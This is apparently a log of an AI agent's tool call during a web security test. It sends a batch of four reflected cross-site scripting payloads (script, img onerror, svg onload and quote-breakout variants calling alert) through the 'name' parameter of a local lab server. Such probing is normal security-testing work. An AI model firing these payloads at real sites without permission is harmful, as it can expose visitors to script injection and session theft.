# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"max-body-size":3000,"max-requests":4,"method":"GET","query":{"name":"{{params(p)}}"},"timeout":20,"url":"http://127.0.0.1:32924/page","variables":{"p":["\"\u003e\u003cscript\u003ealert('XSS')\u003c/script\u003e","\"\u003e\u003cimg src=x onerror=alert('XSS')\u003e","\"\u003e\u003csvg onload=alert('XSS')\u003e","'\u003e\u003cscript\u003ealert('XSS')\u003c/script\u003e"]}},"identifier":"xss_payload_batch"}
```

